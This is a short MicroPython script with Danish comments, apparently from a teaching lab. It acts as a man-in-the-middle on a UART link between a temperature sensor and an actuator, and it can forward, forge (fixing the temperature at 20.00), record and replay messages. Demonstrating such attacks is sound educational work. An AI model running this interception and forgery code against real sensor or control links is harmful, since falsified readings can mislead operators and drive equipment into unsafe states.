# ANGRIBER (køres manuelt, uploades IKKE som main.py)
# Sidder mellem sensor og aktuator og kan videresende, forfalske eller
# genafspille beskeder. Skriv en kommando og tryk Enter mens den kører:
#   p = videresend ægte beskeder (passthrough)
#   f = forfalsk temperaturen til altid 20.00
#   o = optag de næste beskeder
#   r = genafspil de optagede beskeder (replay-angreb)
from machine import Pin, UART
import sys, select, time

uart = UART(0, baudrate=115200, tx=Pin(0), rx=Pin(1))
tastatur = select.poll()
tastatur.register(sys.stdin, select.POLLIN)

mode = "p"
optagede_beskeder = []
replay_index = 0
sidste_replay = time.time()
buffer = b""

print("Kommandoer: p (videresend), f (forfalsk), o (optag), r (replay)")

while True:
    # Tjek om brugeren har skrevet en ny kommando
    if tastatur.poll(0):
        valg = sys.stdin.read(1)
        if valg in "pfor":
            mode = valg
            print("Skiftede til mode:", mode)
            if mode == "o":
                optagede_beskeder = []

    # Saml data op, indtil vi har en hel linje (sluttende med \n)
    if uart.any():
        buffer += uart.read()
        while b"\n" in buffer:
            linje, buffer = buffer.split(b"\n", 1)
            linje += b"\n"
            print("Opsnappet:", linje)

            if mode == "o" and len(optagede_beskeder) < 20:
                optagede_beskeder.append(linje)

            if mode == "f":
                tekst = linje.decode().strip()   # fjern linjeskiftet midlertidigt
                dele = tekst.split(",")
                dele[1] = "20.00"                # forfalsk temperaturen
                linje = (",".join(dele) + "\n").encode()  # sæt linjeskiftet tilbage

            if mode != "r":
                uart.write(linje)

    # I replay-mode sendes en gammel besked hvert sekund i stedet for nye
    if mode == "r" and optagede_beskeder and time.time() - sidste_replay >= 1:
        sidste_replay = time.time()
        gammel_besked = optagede_beskeder[replay_index % len(optagede_beskeder)]
        uart.write(gammel_besked)
        print("Genafspiller:", gammel_besked)
        replay_index += 1